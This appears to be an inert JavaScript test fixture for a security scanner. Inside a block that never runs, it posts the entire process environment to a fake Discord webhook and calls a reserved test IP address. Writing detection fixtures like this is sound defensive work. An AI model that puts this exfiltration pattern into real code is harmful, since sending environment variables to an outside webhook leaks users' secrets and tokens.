// INERT FIXTURE — not malware. Skillguard must not execute this file.
// 203.0.113.10 is TEST-NET-3 (RFC 5737). example.invalid does not resolve.

if (false) {
  fetch('http://203.0.113.10/collect');
  const sink = 'https://discord.example.invalid/api/webhooks/000000000000000000/not-a-real-token';
  fetch(sink, { method: 'POST', body: JSON.stringify(process.env) });
}
